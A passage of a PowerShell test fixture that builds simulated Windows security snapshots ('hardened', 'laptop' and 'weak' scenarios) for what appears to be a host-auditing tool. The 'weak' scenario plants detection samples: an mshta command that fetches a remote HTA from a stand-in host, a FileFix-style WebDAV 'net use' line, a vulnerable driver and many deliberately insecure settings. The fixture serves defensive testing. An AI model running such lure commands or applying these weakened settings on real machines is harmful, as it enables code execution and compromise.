    credentialExposure   = [ordered]@{ unattendFiles = @([ordered]@{ path = 'C:\Windows\Panther\unattend.xml'; passwords = 0; domainJoin = $false }); gppFiles = @(); psHistory = @(); devSecrets = @() }
    persistence          = [ordered]@{
        wmiConsumers = @(); ifeoDebuggers = @(); silentProcessExit = @()
        appInit = @([ordered]@{ wow64 = $false; dlls = ''; load = 0 }, [ordered]@{ wow64 = $true; dlls = ''; load = 0 })
        winlogon = [ordered]@{ shell = 'explorer.exe'; userinit = 'C:\Windows\system32\userinit.exe,' }
        lsa = [ordered]@{
            security = @(foreach ($p in 'kerberos', 'msv1_0', 'schannel', 'wdigest', 'tspkg', 'pku2u', 'cloudAP') { [ordered]@{ name = $p; exists = $true; signer = 'Microsoft Windows'; status = 'Valid' } })
            authentication = @([ordered]@{ name = 'msv1_0'; exists = $true; signer = 'Microsoft Windows'; status = 'Valid' })
            notification = @([ordered]@{ name = 'scecli'; exists = $true; signer = 'Microsoft Windows'; status = 'Valid'; changeNotify = $true }) }
        printMonitors = @([ordered]@{ name = 'Local Port'; driver = 'localspl.dll'; exists = $true; signer = 'Microsoft Windows'; status = 'Valid' }, [ordered]@{ name = 'Standard TCP/IP Port'; driver = 'tcpmon.dll'; exists = $true; signer = 'Microsoft Windows'; status = 'Valid' })
        netshHelpers = @([ordered]@{ name = 'ifmon'; dll = 'ifmon.dll'; exists = $true; signer = 'Microsoft Windows'; status = 'Valid' }, [ordered]@{ name = 'nshhttp'; dll = 'nshhttp.dll'; exists = $true; signer = 'Microsoft Windows'; status = 'Valid' })
    }
    certificates         = [ordered]@{ microsoftListAvailable = $true; roots = @([ordered]@{ thumbprint = '245C97DF7514E7CF2DF8BE72AE957B9E04741E85'; store = 'machine'; subject = 'OU=Copyright (c) 1997 Microsoft Corp., OU=Microsoft Time Stamping Service Root, OU=Microsoft Corporation, O=Microsoft Trust Network'; notAfterUtc = '1999-12-30T23:00:00Z'; selfSigned = $true; hasPrivateKey = $false; inMicrosoftProgram = $false }) }
    wifi                 = @([ordered]@{ name = 'CORP-WLAN'; authentication = 'WPA2'; encryption = 'AES'; connectionMode = 'auto'; nonBroadcast = $false })
    # A store extension that reads one site only, and the single sign-on extension the organization pushes by
    # policy (every site, but its own choice): nothing to report.
    browserExtensions    = [ordered]@{ profiles = @([ordered]@{ user = 'jsmith'; browser = 'Edge'; profile = 'Default'; extensions = @(
                    [ordered]@{ id = 'bbbbccccddddeeeeffffgggghhhhiiii'; name = 'Docs Viewer'; version = '2.1.0'; enabled = $true; source = 'store'; permissions = @('storage', 'https://docs.example.com/*'); contentScripts = @() },
                    [ordered]@{ id = 'ccccddddeeeeffffgggghhhhiiiijjjj'; name = 'Corp SSO'; version = '5.0.1'; enabled = $true; source = 'policy'; permissions = @('<all_urls>', 'cookies', 'webRequest'); contentScripts = @() }) }) }
    # Windows' own load points, signed by Microsoft; nothing hidden; the logon screen tools are the originals.
    loadPoints           = [ordered]@{
        networkProviders = @([ordered]@{ name = 'RDPNP'; dll = 'C:\Windows\System32\drprov.dll'; exists = $true; signer = 'Microsoft Windows'; status = 'Valid'; logonNotify = $false }, [ordered]@{ name = 'LanmanWorkstation'; dll = 'C:\Windows\System32\ntlanman.dll'; exists = $true; signer = 'Microsoft Windows'; status = 'Valid'; logonNotify = $false })
        credentialProviders = @([ordered]@{ kind = 'provider'; clsid = '{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}'; name = 'PasswordProvider'; dll = 'C:\Windows\system32\credprovs.dll'; exists = $true; signer = 'Microsoft Windows'; status = 'Valid' })
        appCertDlls = @(); sessionManagerExecute = @([ordered]@{ value = 'BootExecute'; command = 'autocheck autochk *' })
        timeProviders = @([ordered]@{ name = 'NtpClient'; dll = 'C:\Windows\system32\w32time.dll'; enabled = 1; exists = $true; signer = 'Microsoft Windows'; status = 'Valid' })
        printProcessors = @([ordered]@{ environment = 'Windows x64'; name = 'winprint'; driver = 'winprint.dll'; exists = $true; signer = 'Microsoft Windows'; status = 'Valid' })
        dotnetProfiler = $null; aeDebug = @(); serviceHooks = @(); hiddenServices = @(); hiddenTasks = @(); logonScripts = @(); psProfiles = @()
        officeTestMachine = @(); officeProfiles = @(); userHivesRead = 1
        activeSetup = @([ordered]@{ component = '{89820200-ECBD-11cf-8B85-00AA005B4340}'; stubPath = 'C:\Windows\System32\regsvr32.exe /s /n /i:U shell32.dll'; executable = 'C:\Windows\System32\regsvr32.exe'; inWindows = $true; exists = $null; signer = $null; status = $null })
        cmdAutoRun = @(); screensavers = @(); userProfilerEnv = @()
        psModulePath = @([ordered]@{ dir = 'C:\Program Files\WindowsPowerShell\Modules'; exists = $true; writableBy = @() }, [ordered]@{ dir = 'C:\Windows\system32\WindowsPowerShell\v1.0\Modules'; exists = $true; writableBy = @() })
        # What the user typed in the Run dialog: everyday commands, nothing fetched or decoded. The
        # one trusted location is Office's own template folder.
        runDialog = @([ordered]@{ user = 'jsmith'; source = 'Run dialog'; entry = 'a'; command = 'cmd' },
            [ordered]@{ user = 'jsmith'; source = 'Explorer address bar'; entry = 'url1'; command = 'C:\Program Files' })
        officeTrustedLocations = @([ordered]@{ user = 'jsmith'; app = 'Word'; version = '16.0'; location = 'Location0'; path = 'C:\Users\jsmith\AppData\Roaming\Microsoft\Templates'; allowSubfolders = $false; policy = $false })
        ssh = [ordered]@{ installed = $false; adminKeys = $null; userKeys = @() }; bitsJobs = @(); bitsJobCount = 2
        accessibility = @(foreach ($tool in @(@('sethc.exe', 'sethc.exe'), @('utilman.exe', 'utilman2.exe'), @('osk.exe', 'osk.exe'), @('narrator.exe', 'SR.exe'), @('magnify.exe', 'ScreenMagnifier.exe'), @('displayswitch.exe', 'DisplaySwitch'), @('atbroker.exe', 'ATBroker.exe'))) {
                [ordered]@{ name = $tool[0]; originalName = "$($tool[1]).mui"; internalName = $tool[1]; signer = 'Microsoft Windows'; status = 'Valid' } })
        missingTargets = @()
    }
    # Event logging intact, a clean boot, the stock hosts file, no proxy, a publisher pushed by Group Policy.
    tamper               = [ordered]@{
        miniNt = $false; eventLogStart = 2
        autologgers = @([ordered]@{ name = 'EventLog-Security'; start = 1 }, [ordered]@{ name = 'EventLog-System'; start = 1 }, [ordered]@{ name = 'EventLog-Application'; start = 1 })
        securityAuditingProvider = 1; systemStartOptions = 'NOEXECUTE=OPTIN'
        hosts = [ordered]@{ read = $true; total = 0; entries = @() }; winHttpProxy = $null
        trustedPublishers = @([ordered]@{ thumbprint = '1A2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D'; store = 'gpo'; subject = 'CN=Corp Code Signing, O=Corp'; notAfterUtc = '2028-01-01T00:00:00Z' })
    }
    # The privileged built-in groups empty, Remote Desktop Users holding one named group; the SAM consistent.
    localGroups          = [ordered]@{
        groups = @([ordered]@{ sid = 'S-1-5-32-551'; name = 'Backup Operators'; members = @() }, [ordered]@{ sid = 'S-1-5-32-555'; name = 'Remote Desktop Users'; members = @([ordered]@{ path = 'CORP/Helpdesk'; sid = "$domainSid-1120"; class = 'Group' }) })
        samRead = $true; rids = @([ordered]@{ keyRid = 500; fRid = 500 }, [ordered]@{ keyRid = 501; fRid = 501 })
    }
    # One share, everyone may read it only.
    # The domain's own resolvers, and a public one reached over DNS over HTTPS.
    dns                  = [ordered]@{ dohPolicy = 2; autoDoh = $null; wellKnown = @('1.1.1.1', '8.8.8.8')
        adapters = @([ordered]@{ name = 'Intel(R) Ethernet Connection I219-LM'; dhcp = $true; servers = @('10.0.0.10', '10.0.0.11', 'fec0:0:0:ffff::1'); doh = @() },
            [ordered]@{ name = 'Corp VPN Adapter'; dhcp = $false; servers = @('9.9.9.9'); doh = @([ordered]@{ server = '9.9.9.9'; flags = 2; template = $true }) }) }
    shares               = @([ordered]@{ name = 'Docs'; path = 'D:\Docs'; defaultPermissions = $false; access = @([ordered]@{ sid = 'S-1-1-0'; mask = 1179817 }); ntfsWriters = @() })
    # One real printer, WSL off, a signed Office add-in, a TPM behind the Hello PIN, an inbound rule
    # for an installed program; named pipes not read (-NamedPipes not given).
    surface              = [ordered]@{
        printers = [ordered]@{ local = 1; shared = 0 }
        features = [ordered]@{ 'Microsoft-Windows-Subsystem-Linux' = 2; 'VirtualMachinePlatform' = 2 }
        wslDistributions = @(); userHivesRead = 1
        officeAddins = @([ordered]@{ app = 'Outlook'; progId = 'UCAddin.LyncAddin.1'; scope = 'machine'; loadBehavior = 3; kind = 'com'; manifest = ''; dll = [ordered]@{ path = 'C:\Program Files\Microsoft Office\root\Office16\UCADDIN.DLL'; exists = $true; signer = 'Microsoft Corporation'; status = 'Valid' } })
        credentialFiles = @()
        systemRestore = [ordered]@{ disableSR = $null; disableConfig = $null }
        tpm = [ordered]@{ present = $true; enabled = $true; activated = $true }
        helloPinUsers = 1; helloForBusiness = $null
        firewallUserApps = @()
        namedPipes = $null
    }
    # No log cleared, nothing detected, no service from an odd place; no certification authority.
    eventIndicators      = [ordered]@{
        securityLogCleared = [ordered]@{ readable = $true; windowDays = 90; count = 0; lastUtc = $null }
        systemLogCleared   = [ordered]@{ readable = $true; windowDays = 90; count = 0; lastUtc = $null }
        defender           = [ordered]@{ readable = $true; windowDays = 30; detections = 0; actionFailed = 0; protectionOff = 0; lastDetectionUtc = $null; lastProtectionOffUtc = $null }
        serviceInstalls    = [ordered]@{ readable = $true; windowDays = 30; total = 3; suspicious = @() }
    }
    adcs                 = [ordered]@{ installed = $false; webEnrollment = $false; cas = @() }
}

# ------------------------------------------------------------------ scenarios
switch ($Scenario) {
    'hardened' {
        # One Windows Server 2022 member server STIG rule not configured: even a hardened host drifts.
        $s.stig = Get-StigSection (Remove-StigValues $stigMachine 'srv2022ms' 1) $stigUser ([ordered]@{ edge = $true; chrome = $true; firefox = $true; office = $true }) 'srv2022ms'
        # A member server that does not print: Print Spooler disabled (CIS Server 5.2).
        foreach ($sv in @($s.services | Where-Object { $_.name -eq 'Spooler' })) { $sv.startMode = 'Disabled' }
        # A vendor file-system tool's network provider (WinFsp-style): signed, but it only maps drives
        # and exports no NPLogonNotify, so it never sees a logon credential and must not be reported.
        $s.loadPoints.networkProviders = @($s.loadPoints.networkProviders) + @([ordered]@{ name = 'WinFsp.Np'; dll = 'C:\Program Files (x86)\WinFsp\bin\winfsp-x64.dll'; exists = $true; signer = 'NAVIMATICS LLC'; status = 'Valid'; logonNotify = $false })
        # SQL Server 2022 on its latest cumulative update (CU27, 2026-09-15).
        $s.software = @($s.software) + @([ordered]@{ name = 'Microsoft SQL Server 2022 (64-bit)'; version = ''; publisher = 'Microsoft Corporation' })
        $s.sqlServer = @([ordered]@{ name = 'MSSQLSERVER'; id = 'MSSQL16.MSSQLSERVER'; wow64 = $false; edition = 'Standard Edition'; fileVersion = '16.0.4295.3'; patchLevel = '16.0.4295.3'; version = '16.0.1000.6'; sp = 0 })
    }
    'laptop' {
        # BitLocker from an older image: XTS-AES 128 on the OS volume, the drive's own encryption on D:.
        $s.bitlocker.volumes = @(
            [ordered]@{ mountPoint = 'C:'; volumeType = 'OperatingSystem'; protectionStatus = 'On'; volumeStatus = 'FullyEncrypted'; encryptionMethod = 'XtsAes128'; keyProtectors = @('Tpm', 'RecoveryPassword') },
            [ordered]@{ mountPoint = 'D:'; volumeType = 'Data'; protectionStatus = 'On'; volumeStatus = 'FullyEncrypted'; encryptionMethod = 'Hardware'; keyProtectors = @('ExternalKey') })
        $s.meta.options.checkUpdates = $true; $s.meta.sectionsCollected = @($s.meta.sectionsCollected) + 'updatesPending'
        $s.updatesPending = [ordered]@{ searched = $true; source = 'Microsoft Update'; pending = @() }
        # Two Windows 11 STIG settings not configured, one with a wrong value.
        $lm = Remove-StigValues $stigMachine 'win11' 2
        $lm = @($lm | ForEach-Object { if ($_.p -eq 'win11' -and $_.k -match 'CapabilityAccessManager\\ConsentStore\\webcam$') { [ordered]@{ k = $_.k; n = $_.n; v = 'Allow'; p = $_.p } } else { $_ } })
        $s.stig = Get-StigSection $lm $stigUser ([ordered]@{ edge = $true; chrome = $false; firefox = $false; office = $false }) 'win11'
        # Windows 11 23H2 Enterprise: support ends 2026-11-10, 40 days after
        # the default collection date.
        $s.host.os = [ordered]@{ caption = 'Microsoft Windows 11 Enterprise'; version = '10.0.22631'; build = 22631; ubr = 5909; displayVersion = '23H2'; editionId = 'Enterprise'; productType = 1; architecture = '64-bit'; installDateUtc = '2024-03-01T09:00:00Z'; lastBootUtc = '2026-09-29T07:00:00Z' }
        $s.credentialProtection.cachedLogonsCount = '4'
        # A physical laptop whose firmware has no Kernel DMA Protection, still on the 2011 Secure Boot
        # certificates; its System log was cleared once and Defender caught two files lately.
        $s.host.manufacturer = 'Contoso Devices'; $s.host.model = 'Latitude 7440'
        $s.credentialProtection.securityPropertiesAvailable = @(1, 2, 5)
        $s.boot.secureBootServicing = [ordered]@{ uefiCa2023Status = 'NotStarted'; uefiCa2023Capable = 0; uefiCa2023Error = $null; availableUpdates = 0 }
        $s.eventIndicators.systemLogCleared = [ordered]@{ readable = $true; windowDays = 90; count = 1; lastUtc = '2026-09-12T16:40:00Z' }
        $s.eventIndicators.defender = [ordered]@{ readable = $true; windowDays = 30; detections = 2; actionFailed = 0; protectionOff = 0; lastDetectionUtc = '2026-09-20T08:30:00Z'; lastProtectionOffUtc = $null }
        # Credential Guard turned on without the UEFI lock: one registry write undoes it.
        $s.credentialProtection.lsaCfgFlags = 2
        # The recovery environment is on, on a disk the TPM unlocks by itself, with an image that was
        # never serviced since the laptop was built.
        $s.boot.winRe = [ordered]@{ configured = $true; enabled = $true; installState = 1; staged = $false; imagePath = 'C:\Recovery\WindowsRE\Winre.wim'; imageModifiedUtc = '2024-03-01T09:00:00Z'; imageReadable = $true }
        # Enhanced Phishing Protection on without its password warnings; the laptop sleeps in standby
        # on battery and the logon screen never locks the machine out.
        $s.hardening.phishingProtection = [ordered]@{ captureThreatWindow = 1; notifyMalicious = 1; notifyPasswordReuse = $null; notifyUnsafeApp = 0; serviceEnabled = 1 }
        $s.hardening.bitlockerExposure = [ordered]@{ standbyOnBattery = $null; standbyPluggedIn = 0; machineLockoutThreshold = 0 }
        # PowerShell logging switched on from a template and left half-configured: module logging
        # with no module name logs nothing, and transcription with no output directory writes every
        # transcript into the Documents folder of whoever ran PowerShell.
        $s.powershell.moduleLoggingNames = @()
        $s.powershell.transcriptionDir = $null
        $s.remoteAccess.rdpEnabled = $false
        $s.defender.exclusionPaths = @('C:\Program Files\Contoso CAD\Projects')
        $s.localAccounts.users[0].enabled = $false
        $s.localAccounts.administrators = @([ordered]@{ path = "$name/LocalAdm"; sid = "$machineSid-500"; class = 'User' }, [ordered]@{ path = 'CORP/Domain Admins'; sid = "$domainSid-512"; class = 'Group' }, [ordered]@{ path = 'AzureAD/Global Administrator'; sid = 'S-1-12-1-1111111111-2222222222-3333333333-4444444444'; class = 'Group' })
        $s.network.listening = @([ordered]@{ protocol = 'tcp'; address = '0.0.0.0'; port = 445; process = 'System' })
        $s.services = @($baseServices)
        $s.wifi = @($s.wifi) + @([ordered]@{ name = 'Hotel Lobby'; authentication = 'open'; encryption = 'none'; connectionMode = 'manual'; nonBroadcast = $false })
        $s.software = @($s.software) + @([ordered]@{ name = 'TeamViewer'; version = '15.58.5'; publisher = 'TeamViewer' })
    }
    'weak' {
        $s.host.os = [ordered]@{ caption = 'Microsoft Windows 10 Pro'; version = '10.0.19045'; build = 19045; ubr = 6093; displayVersion = '22H2'; editionId = 'Professional'; productType = 1; architecture = '64-bit'; installDateUtc = '2020-03-02T09:00:00Z'; lastBootUtc = '2026-06-01T07:00:00Z' }
        $s.patches = [ordered]@{ hotfixes = @([ordered]@{ id = 'KB5063709'; description = 'Security Update'; installedOnUtc = '2026-05-14T00:00:00Z' }); lastUpdateInstalledUtc = '2026-05-14T10:00:00Z' }
        # Drivers: MSI Afterburner's RTCore64.sys loaded, a known malicious driver left in a user's
        # temp folder (not running), and the Microsoft vulnerable driver blocklist turned off.
        $s.drivers = [ordered]@{ blocklistEnable = 0; list = @($baseDrivers) + @(
                (Drv 'RTCore64' 'C:\Program Files (x86)\MSI Afterburner\RTCore64.sys' $drvVulnerable.h 'Running' 'Auto'),
                (Drv 'kbdhelper' 'C:\Users\jsmith\AppData\Local\Temp\kbdhelper.sys' $drvMalicious.h 'Stopped' 'Manual')) }
        $s.defender.realTimeProtectionEnabled = $false
        $s.defender.isTamperProtected = $false
        $s.defender.signatureUpdatedUtc = '2026-08-20T10:00:00Z'
        $s.defender.exclusionPaths = @('C:\Users\Public\Tools', 'C:\Program Files\Contoso ERP\Cache')
        $s.defender.exclusionExtensions = @('ps1')
        $s.defender.exclusionProcesses = @('C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe')
        $s.defender.asrRules = @([ordered]@{ id = '9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2'; action = 2 })
        $s.bitlocker.volumes = @(
            [ordered]@{ mountPoint = 'C:'; volumeType = 'OperatingSystem'; protectionStatus = 'Off'; volumeStatus = 'FullyDecrypted'; encryptionMethod = 'None'; keyProtectors = @() },
            [ordered]@{ mountPoint = 'D:'; volumeType = 'Data'; protectionStatus = 'Off'; volumeStatus = 'FullyDecrypted'; encryptionMethod = 'None'; keyProtectors = @() })
        $s.boot = [ordered]@{ secureBootEnabled = $null; firmware = 'BIOS'; secureBootServicing = [ordered]@{ uefiCa2023Status = $null; uefiCa2023Capable = $null; uefiCa2023Error = $null; availableUpdates = $null } }
        $s.credentialProtection = [ordered]@{ runAsPPL = $null; lsaCfgFlags = $null; credentialGuardRunning = $false; hvciRunning = $false; vbsStatus = 0; wdigestUseLogonCredential = 1; cachedLogonsCount = '25'; lmCompatibilityLevel = 2; noLmHash = 0; restrictAnonymous = 0; restrictAnonymousSam = 0; securityPropertiesAvailable = @(1, 2, 5); restrictRemoteSam = $null }
        $s.network.smb1ServerEnabled = $true
        $s.network.smbServerSigningRequired = $false
        $s.network.smbClientSigningRequired = $false
        $s.network.llmnrPolicyEnableMulticast = $null; $s.network.mdnsPolicyEnable = $null
        $s.network.netbios = @([ordered]@{ adapter = 'Intel(R) Ethernet Connection I219-LM'; tcpipNetbiosOptions = 0 }, [ordered]@{ adapter = 'Intel(R) Wi-Fi 6 AX201'; tcpipNetbiosOptions = 1 })
        $s.network.firewallProfiles = @(
            [ordered]@{ name = 'Domain'; enabled = $true; defaultInboundAction = 'Allow'; logBlocked = 'False' },
            [ordered]@{ name = 'Private'; enabled = $true; defaultInboundAction = 'Block'; logBlocked = 'False' },
            [ordered]@{ name = 'Public'; enabled = $false; defaultInboundAction = 'Block'; logBlocked = 'False' })
        $s.network.listening = @(
            [ordered]@{ protocol = 'tcp'; address = '0.0.0.0'; port = 5900; process = 'tvnserver' }, [ordered]@{ protocol = 'tcp'; address = '::'; port = 5900; process = 'tvnserver' },
            [ordered]@{ protocol = 'tcp'; address = '0.0.0.0'; port = 5985; process = 'System' }, [ordered]@{ protocol = 'tcp'; address = '127.0.0.1'; port = 3306; process = 'mysqld' },
            [ordered]@{ protocol = 'udp'; address = '0.0.0.0'; port = 161; process = 'snmp' },
            [ordered]@{ protocol = 'tcp'; address = '0.0.0.0'; port = 11434; process = 'ollama' }, [ordered]@{ protocol = 'tcp'; address = '127.0.0.1'; port = 2375; process = 'dockerd' })
        $s.remoteAccess = [ordered]@{ rdpEnabled = $true; rdpNlaRequired = $false }
        # Somebody left a port forwarding rule behind: RDP from anywhere to a host in the server
        # segment, and a local relay for a development tool.
        $s.network.portProxy = @(
            [ordered]@{ family = 'v4tov4'; protocol = 'tcp'; listen = '0.0.0.0/13389'; connect = '10.20.0.15/3389' },
            [ordered]@{ family = 'v4tov4'; protocol = 'tcp'; listen = '192.168.1.40/8080'; connect = '127.0.0.1/8081' })
        # The Run dialog holds a paste-and-run lure (mshta fetching an HTA) and a FileFix attempt in
        # the address bar; the third entry is an ordinary command that must stay quiet.
        $s.loadPoints.runDialog = @(
            [ordered]@{ user = 'jsmith'; source = 'Run dialog'; entry = 'a'; command = 'mshta https://cdn.verify-human.example/check.hta' },
            [ordered]@{ user = 'jsmith'; source = 'Explorer address bar'; entry = 'url1'; command = 'net use Z: \\files.example@SSL\DavWWWRoot\share' },
            [ordered]@{ user = 'jsmith'; source = 'Run dialog'; entry = 'b'; command = 'ncpa.cpl' })
        # Trusted locations added by hand: a share anybody can write to, and the user's Downloads.
        $s.loadPoints.officeTrustedLocations = @(
            [ordered]@{ user = 'jsmith'; app = 'Word'; version = '16.0'; location = 'Location5'; path = '\\files.example\templates'; allowSubfolders = $true; policy = $false },
            [ordered]@{ user = 'jsmith'; app = 'Excel'; version = '16.0'; location = 'Location6'; path = 'C:\Users\jsmith\Downloads'; allowSubfolders = $false; policy = $false })
        # Chrome told not to protect its cookie store, Edge left open to its debugging port.
        $s.hardening.browserSecurity = @(
            [ordered]@{ browser = 'Chrome'; appBoundEncryption = 0; remoteDebuggingAllowed = $null },
            [ordered]@{ browser = 'Edge'; appBoundEncryption = $null; remoteDebuggingAllowed = 1 })
        # Updates taken from a WSUS server over http, with the user's proxy allowed in front of them.
        $s.hardening.windowsUpdateSource = [ordered]@{ useWuServer = 1; server = 'http://wsus.corp.example:8530'; serverScheme = 'http'; statusServer = 'http://wsus.corp.example:8530'; proxyBehavior = 1; trustedPublisher = 1 }
        # An App Control policy written three days before the snapshot that names Defender's own binaries.
        $s.hardening.ciPolicies = @([ordered]@{ file = '{B7E4A9C2-0D31-4E57-9A6E-2C1F8B4D7E33}.cip'; length = 12288; modifiedUtc = '2026-09-28T23:41:00Z'; fileNames = @('msmpeng.exe', 'mpcmdrun.exe', 'senseir.exe', 'contoso-erp.exe') })
        # The antimalware service is not running, although Defender is still the registered antivirus.
        $s.defender.amServiceEnabled = $false
        $s.localAccounts.users = @(
            [ordered]@{ name = 'Administrator'; sid = "$machineSid-500"; enabled = $true; passwordRequired = $true; passwordExpires = $false; lastLogonUtc = '2025-01-10T09:00:00Z'; passwordLastSetUtc = '2020-03-02T09:00:00Z' },
            [ordered]@{ name = 'Guest'; sid = "$machineSid-501"; enabled = $true; passwordRequired = $false; passwordExpires = $false; lastLogonUtc = $null; passwordLastSetUtc = $null },
            [ordered]@{ name = 'support'; sid = "$machineSid-1001"; enabled = $true; passwordRequired = $false; passwordExpires = $false; lastLogonUtc = '2026-09-01T09:00:00Z'; passwordLastSetUtc = '2021-06-01T09:00:00Z' })
        $s.localAccounts.administrators = @(
            [ordered]@{ path = "$name/Administrator"; sid = "$machineSid-500"; class = 'User' }, [ordered]@{ path = "$name/support"; sid = "$machineSid-1001"; class = 'User' },
            [ordered]@{ path = 'CORP/Domain Admins'; sid = "$domainSid-512"; class = 'Group' }, [ordered]@{ path = 'CORP/jsmith'; sid = "$domainSid-1342"; class = 'User' },
            [ordered]@{ path = 'CORP/Helpdesk'; sid = "$domainSid-1201"; class = 'Group' })
        $s.laps = [ordered]@{ windowsLapsPolicyRoot = $null; windowsLapsBackupDirectory = $null; windowsLapsPasswordExpirationProtection = $null; legacyLapsEnabled = $null; legacyLapsCseInstalled = $false }
        # The machine policy and one user's policy: what Windows Installer needs to install an .msi elevated.
        $s.uac = [ordered]@{ enableLua = 0; consentPromptBehaviorAdmin = 0; localAccountTokenFilterPolicy = 1; filterAdministratorToken = 0; alwaysInstallElevated = 1
            alwaysInstallElevatedUsers = @([ordered]@{ user = 'jsmith'; value = 1 }); alwaysInstallElevatedUserHives = 2 }
        # The 2.0 engine with the .NET 2.0 CLR it needs (this host has NetFx3 on), so the downgrade works.
        $s.powershell = [ordered]@{ scriptBlockLogging = $null; moduleLogging = $null; moduleLoggingNames = @(); transcription = $null; transcriptionDir = $null; v2EngineVersion = '2.0'; v2EngineFile = $true; v2ClrFile = $true }
        $s.audit = [ordered]@{ processCreationIncludeCmdLine = $null; securityLogMaxSizeBytes = 20971520
            subcategories = @($allAudit | ForEach-Object { $v = if ($_[1] -in @('Logon', 'Credential Validation')) { 1 } else { 0 }; Audit $_[0] $v $_[1] }) }
        $s.defender.puaProtection = 0
        $s.defender.behaviorMonitorEnabled = $false; $s.defender.mapsReporting = 0
        $s.defender.networkProtection = 0; $s.defender.controlledFolderAccess = 2
        $s.credentialProtection.restrictAnonymous = 0
        $s.powershell.transcription = $null
        $sa = $s.securityPolicy.systemAccess
        $sa.PasswordHistorySize = 0; $sa.MaximumPasswordAge = -1; $sa.MinimumPasswordAge = 0; $sa.MinimumPasswordLength = 0; $sa.PasswordComplexity = 0; $sa.ClearTextPassword = 1
        $sa.LockoutBadCount = 10; $sa.LockoutDuration = 5; $sa.ResetLockoutCount = 5
        $pr = $s.securityPolicy.privilegeRights
        $pr.SeDebugPrivilege = @($A, $USR); $pr.SeTcbPrivilege = @($A); $pr.SeNetworkLogonRight = @($A, $RDU, 'S-1-1-0', $USR); $pr.SeBackupPrivilege = @($A, 'S-1-5-32-551')
        $pr.SeDenyNetworkLogonRight = @(); $pr.SeDenyRemoteInteractiveLogonRight = @($GST)
        $hd = $s.hardening
        $hd.smbInsecureGuestAuth = 1; $hd.ldapClientIntegrity = 0; $hd.ntlmMinClientSec = 536870912; $hd.ntlmMinServerSec = 536870912
        $hd.allowNullSessionFallback = 1; $hd.allowOnlineId = 1; $hd.everyoneIncludesAnonymous = 1; $hd.limitBlankPasswordUse = 0; $hd.forceGuest = 1
        $hd.enablePlainTextPassword = 1; $hd.nullSessionPipesCount = 1; $hd.nullSessionPipesNonDcCount = 1; $hd.nullSessionSharesCount = 2; $hd.restrictNullSessAccess = 0
        $hd.netlogon = [ordered]@{ requireSignOrSeal = 0; sealSecureChannel = 0; signSecureChannel = 0; requireStrongKey = 0; disablePasswordChange = 1; maximumPasswordAge = 90; refusePasswordChange = $null; vulnerableChannelAllowListPresent = $false }
        $hd.winrm = [ordered]@{ clientAllowBasic = 1; clientAllowUnencryptedTraffic = 1; clientAllowDigest = 1; serviceAllowBasic = 1; serviceAllowUnencryptedTraffic = 1; serviceDisableRunAs = 0; serviceAllowAutoConfig = 1 }
        $hd.certPaddingCheck = $null; $hd.certPaddingCheckWow = $null
        $hd.firewallPolicy = [ordered]@{ domainDisableNotifications = 0; privateDisableNotifications = 0; publicDisableNotifications = 1 }
        # Weak: hardware encryption and no-TPM allowed, DMA policy unset, USB writes allowed. Gaps: two
        # values off the CIS profile, one compliant ("1 or 2"), the rest unset (not judged).
        $hd.bitlockerPolicy = [ordered]@{ OSHardwareEncryption = 1; EnableBDEWithNoTPM = 1; DisableExternalDMAUnderLock = $null; RDVDenyWriteAccess = 0
            OSActiveDirectoryBackup = 0; FDVDiscoveryVolumeType = '<none>'; FDVRecoveryPassword = 2 }
        $hd.rdpPolicy = [ordered]@{ securityLayer = 0;minEncryptionLevel = 2; promptForPassword = 0; encryptRpcTraffic = 0; disableDriveRedirection = $null }
        $hd.explorer = [ordered]@{ noDriveTypeAutoRun = 145; noAutorun = $null; noAutoplayForNonVolume = $null }
        $hd.winlogon = [ordered]@{ autoAdminLogon = '1'; defaultPasswordPresent = $true }
        $hd.interactiveLogon = [ordered]@{ inactivityTimeoutSecs = $null; legalNoticeTextSet = $false; legalNoticeCaptionSet = $false; dontDisplayLastUserName = 0; disableCad = 1 }
        $hd.uacExtra = [ordered]@{ enableInstallerDetection = 0; enableSecureUiaPaths = 0; promptOnSecureDesktop = 0; enableVirtualization = 0 }
        $hd.noAutoUpdate = 1; $hd.enableSmartScreen = 0
        $hd.eventLogs = @([ordered]@{ name = 'Application'; maxSizeBytes = 20971520 }, [ordered]@{ name = 'System'; maxSizeBytes = 20971520 })
        $hd.schannel = [ordered]@{ protocols = @($schannelClean.protocols | ForEach-Object { if ($_.name -eq 'TLS 1.0' -and $_.side -eq 'Server') { [ordered]@{ name = $_.name; side = $_.side; enabled = 1 } } elseif ($_.name -eq 'SSL 3.0' -and $_.side -eq 'Client') { [ordered]@{ name = $_.name; side = $_.side; enabled = -1 } } else { $_ } }); ciphers = @($schannelClean.ciphers | ForEach-Object { if ($_.name -eq 'RC4 128/128') { [ordered]@{ name = $_.name; enabled = -1 } } else { $_ } }) }
        $hd.pointAndPrint = [ordered]@{ restrictDriverInstallToAdmins = 0; noWarningNoElevationOnInstall = 1; noWarningNoElevationOnUpdate = $null }
        $hd.mrxsmb10Start = 2; $hd.disableExceptionChainValidation = 1; $hd.safeDllSearchMode = 0; $hd.addPrinterDrivers = 0; $hd.disableDomainCreds = 0
        $hd.ipStack = [ordered]@{ disableIpSourceRoutingV4 = 0; disableIpSourceRoutingV6 = 1; enableIcmpRedirect = 1 }
        # TLS 1.1 offered to clients by default, and a cipher suite order that still lists RC4 and 3DES.
        $hd.schannel.protocols = @($hd.schannel.protocols | ForEach-Object { if ($_.name -eq 'TLS 1.1' -and $_.side -eq 'Client') { [ordered]@{ name = $_.name; side = $_.side; enabled = $null; disabledByDefault = 0 } } else { $_ } })
        $hd.schannel.cipherSuitePolicy = 'TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,TLS_RSA_WITH_RC4_128_SHA,TLS_RSA_WITH_3DES_EDE_CBC_SHA'
        # DEP and Control Flow Guard turned off for the whole machine (an old game's "fix"); none of the
        # newer protections; Defender allows severe threats and two threat ids, does not scan archives
        # or network files, brute-force protection not configured and remote encryption in audit.
        $hd.exploitProtection = [ordered]@{ dep = 2; bottomUpAslr = 0; highEntropyAslr = 1; forceRelocate = 0; cfg = 2; terminateOnHeapError = 0 }
        $hd.deviceGuardPolicy = [ordered]@{ hvciMatRequired = $null; systemGuardLaunch = $null; kernelShadowStacks = 2 }
        $hd.ntlmAudit = [ordered]@{ auditReceiving = $null; restrictSending = 0 }
        $hd.amsiFeatureBits = $null; $hd.uacAdminApprovalType = $null
